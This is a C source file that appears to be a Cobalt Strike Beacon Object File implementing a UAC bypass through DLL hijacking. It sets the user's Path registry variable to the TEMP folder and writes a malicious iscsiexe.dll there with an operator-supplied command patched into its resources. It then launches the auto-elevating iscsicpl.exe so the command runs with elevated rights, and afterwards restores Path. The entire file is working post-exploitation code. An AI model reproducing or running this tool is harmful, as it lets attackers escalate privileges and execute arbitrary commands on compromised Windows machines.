#include <windows.h>
#include <stdbool.h>
#include "isciexe.h"
#include "isciexe_org.h"
#include "beacon.h"

#define MAX_ENV_SIZE 32767

DECLSPEC_IMPORT BOOL WINAPI ADVAPI32$OpenProcessToken(HANDLE, DWORD, PHANDLE);
DECLSPEC_IMPORT BOOL WINAPI ADVAPI32$GetTokenInformation(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, PDWORD);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT DWORD WINAPI KERNEL32$GetLastError();
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$GetCurrentProcess();
DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$HeapAlloc(HANDLE, DWORD, SIZE_T);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$GetProcessHeap();
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$HeapFree(HANDLE, DWORD, LPVOID);
DECLSPEC_IMPORT BOOL WINAPI ADVAPI32$IsValidSid(PSID);
DECLSPEC_IMPORT LSTATUS WINAPI ADVAPI32$RegOpenKeyExW(HKEY, LPCWSTR, DWORD, REGSAM, PHKEY);
DECLSPEC_IMPORT LSTATUS WINAPI ADVAPI$RegCloseKey(HKEY);
DECLSPEC_IMPORT LSTATUS WINAPI ADVAPI32$RegSetValueExW(HKEY, LPCWSTR, DWORD, DWORD, const BYTE*, DWORD);
DECLSPEC_IMPORT BOOL WINAPI ADVAPI32$ConvertSidToStringSidW(PSID, LPWSTR*);
DECLSPEC_IMPORT LSTATUS WINAPI ADVAPI32$RegGetValueW(HKEY, LPCWSTR, LPCWSTR, DWORD, LPDWORD, PVOID, LPDWORD);
DECLSPEC_IMPORT DWORD WINAPI KERNEL32$GetEnvironmentVariableW(LPCWSTR, LPWSTR, DWORD);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$BeginUpdateResourceW(LPCWSTR, BOOL);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$UpdateResourceW(HANDLE, LPCWSTR, LPCWSTR, WORD, LPVOID, DWORD);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$EndUpdateResourceW(HANDLE, BOOL);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateFileW(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$WriteFile(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
DECLSPEC_IMPORT BOOL WINAPI SHELL32$ShellExecuteExW(SHELLEXECUTEINFOW*);

bool ExtractResource(BYTE* dllBytes, unsigned int dllLen, WCHAR* file_path)
{
	HANDLE hFile = KERNEL32$CreateFileW(file_path, GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	
	if (hFile == INVALID_HANDLE_VALUE) {
		BeaconPrintf(CALLBACK_ERROR, "Error in creating dll file: %ls", file_path);
		return false;
	}

	DWORD bytes_write_to_file = 0;

	if (!KERNEL32$WriteFile(hFile, dllBytes, dllLen, &bytes_write_to_file, NULL)) {
		BeaconPrintf(CALLBACK_ERROR, "Error in writing dll file: %ls", file_path);
		return false;
	}

	KERNEL32$CloseHandle(hFile);

	return true;
}

PVOID my_memcpy(PVOID dest, PVOID src, size_t size)
{
	BYTE* p1 = dest;
	BYTE* p2 = src;

	for (size_t i = 0; i < size; i++) {
		p1[i] = p2[i];
	}

	return dest;
}

size_t my_wcslen(WCHAR* string)
{
	size_t num = 0;

	for (size_t i = 0; string[i] != L'\0'; i++) {
		num++;
	}

	return num;
}

WCHAR* concat(WCHAR* str1, WCHAR* str2)
{
	WCHAR* p1 = str1;
	WCHAR* p2 = str2;
	size_t size = my_wcslen(str1) + my_wcslen(str2) + 1;

	WCHAR* full_path = KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, size * sizeof(WCHAR));
	WCHAR* pfull_path = full_path;
	
	if (full_path == NULL) {
		BeaconPrintf(CALLBACK_ERROR, "Error in allocating memory (concat func).");
		return NULL;
	}

	for (size_t i = 0; p1[i] != L'\0'; i++) {
		*full_path = p1[i];
		full_path++;
	}

	for (size_t i = 0; p2[i] != L'\0'; i++) {
		full_path[i] = p2[i];
	}
	
	return pfull_path;
}

void go(char* args, int len)
{
	datap parser;
	int num_args = 0;
	HANDLE hProc = NULL;
	PTOKEN_USER ptoken_info = NULL;
	DWORD sSize = 0;
	WCHAR* user_sid = NULL;
	HKEY hRegKey = NULL;
	WCHAR* cmdpath = NULL;
	SHELLEXECUTEINFOW shinfo = { 0 };

	BeaconDataParse(&parser, args, len);

	cmdpath = (WCHAR*)BeaconDataExtract(&parser, NULL);

	if (cmdpath == NULL) {
		BeaconPrintf(CALLBACK_ERROR, "[!] Error, you must supply a command e.g. c:\\windows\\system32\\cmd.exe\n");
		return;
	}

	if (!ADVAPI32$OpenProcessToken(KERNEL32$GetCurrentProcess(), TOKEN_QUERY, &hProc)) {
		BeaconPrintf(CALLBACK_ERROR, "Error in getting token.");
		return;
	}

	ADVAPI32$GetTokenInformation(hProc, TokenUser, NULL, 0, &sSize);
	ptoken_info = KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sSize);

	if (ptoken_info == NULL) {
		BeaconPrintf(CALLBACK_ERROR, "Error in allocating memory.");
		return;
	}

	if (ADVAPI32$GetTokenInformation(hProc, TokenUser, ptoken_info, sSize, &sSize)) {
		KERNEL32$CloseHandle(hProc);
	}
	else {
		BeaconPrintf(CALLBACK_ERROR, "Error in getting information about token.");
		return;
	}

	if (!ADVAPI32$IsValidSid(ptoken_info->User.Sid)) {
		BeaconPrintf(CALLBACK_ERROR, "Invalid SID.");
		return;
	}

	if (!ADVAPI32$ConvertSidToStringSidW(ptoken_info->User.Sid, &user_sid)) {
		BeaconPrintf(CALLBACK_ERROR, "Error in converting SID to wstring.");
		return;
	}

	LSTATUS open_key_status = ADVAPI32$RegOpenKeyExW(HKEY_CURRENT_USER, L"Environment", 0, KEY_READ | KEY_WRITE, &hRegKey);
	if (open_key_status != ERROR_SUCCESS) {
		BeaconPrintf(CALLBACK_ERROR, "Error in opening registry key: %ld", open_key_status);
		return;
	}

	WCHAR* TempDir = KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, MAX_ENV_SIZE * sizeof(WCHAR));
	
	if (TempDir == NULL) {
		BeaconPrintf(CALLBACK_ERROR, "Error in allocating memory (Temp dir).");
		return;
	}

	if (KERNEL32$GetEnvironmentVariableW(L"TEMP", TempDir, MAX_ENV_SIZE) == 0) {
		BeaconPrintf(CALLBACK_ERROR, "Error in getting TEMP path.");
		return;
	}

	BeaconPrintf(CALLBACK_OUTPUT, "Temp path: %ls\n", TempDir);

	WCHAR* BackupPath = KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, MAX_ENV_SIZE * sizeof(WCHAR));

	if (BackupPath == NULL) {
		BeaconPrintf(CALLBACK_ERROR, "Error in allocating memory (backup path).");
		return;
	}

	DWORD path_size = MAX_ENV_SIZE * sizeof(WCHAR);
	LSTATUS get_value_status = ADVAPI32$RegGetValueW(hRegKey, NULL, L"Path", RRF_RT_REG_SZ, NULL, BackupPath, &path_size);

	if (get_value_status != ERROR_SUCCESS) {
		BeaconPrintf(CALLBACK_ERROR, "Error in getting Path variable: %d", get_value_status);
		return;
	}

	BeaconPrintf(CALLBACK_OUTPUT, "Backup Path: %ls\n", BackupPath);

	if (ADVAPI32$RegSetValueExW(hRegKey, L"Path", 0, REG_EXPAND_SZ, (const BYTE*)TempDir, MAX_ENV_SIZE) != ERROR_SUCCESS) {
		BeaconPrintf(CALLBACK_ERROR, "Error in returning key value.");
		return;
	}

	WCHAR* PatchPath = concat(TempDir, L"\\iscsiexe.dll");
	WCHAR* OrigPath = concat(TempDir, L"\\iscsiexe_org.dll");

	if (ExtractResource(iscsiexe_org_dll, iscsiexe_org_dll_len, OrigPath)) {
		if (ExtractResource(iscsiexe_dll, iscsiexe_dll_len, PatchPath)) {
			WCHAR* data[7] = { L"", L"", L"", L"", L"", cmdpath, L"" };

			size_t sBuffer = (7 * sizeof(WCHAR) + my_wcslen(cmdpath) * sizeof(WCHAR));

			WCHAR* buffer = KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sBuffer);

			if (buffer == NULL) {
				BeaconPrintf(CALLBACK_ERROR, "Error in allocating memory(for buffer).");
				return;
			}

			size_t bPos = 0;

			for (size_t i = 0; i < sizeof(data) / sizeof(data[0]); i++) {
				size_t str_len = my_wcslen(data[i]);
				buffer[bPos] = str_len;
				bPos++;
				if (str_len > 0) {
					my_memcpy(&buffer[bPos], data[i], str_len * sizeof(WCHAR));
					bPos += str_len;
				}
			}

			HANDLE hPE = KERNEL32$BeginUpdateResourceW(PatchPath, false);

			bool bResult;
			bResult = KERNEL32$UpdateResourceW(hPE, MAKEINTRESOURCEW(6), MAKEINTRESOURCEW(7), MAKELANGID(LANG_ENGLISH, SUBLANG_ENGLISH_US), (PVOID)&buffer[0], sBuffer * sizeof(WORD));
			bResult = KERNEL32$EndUpdateResourceW(hPE, FALSE);

			RtlSecureZeroMemory(&shinfo, sizeof(shinfo));
			shinfo.cbSize = sizeof(shinfo);
			shinfo.fMask = SEE_MASK_NOCLOSEPROCESS;
			shinfo.lpFile = L"c:\\Windows\\syswow64\\iscsicpl.exe";
			shinfo.lpParameters = L""; // parameters
			shinfo.lpDirectory = NULL;
			shinfo.nShow = SW_SHOW;
			shinfo.lpVerb = NULL;
			bResult = SHELL32$ShellExecuteExW(&shinfo);
			KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), HEAP_NO_SERIALIZE, buffer);
			if (bResult) {
				BeaconPrintf(CALLBACK_OUTPUT, "[+] Success\n");
			}
		}
	}

	if (ADVAPI32$RegSetValueExW(hRegKey, L"Path", 0, REG_EXPAND_SZ, (const BYTE*)BackupPath, MAX_ENV_SIZE) != ERROR_SUCCESS) {
		BeaconPrintf(CALLBACK_ERROR, "Error in returning key value.");
		return;
	}

	KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), HEAP_NO_SERIALIZE, PatchPath);
	KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), HEAP_NO_SERIALIZE, OrigPath);
	KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), HEAP_NO_SERIALIZE, ptoken_info);
	KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), HEAP_NO_SERIALIZE, TempDir);
	KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), HEAP_NO_SERIALIZE, BackupPath);
}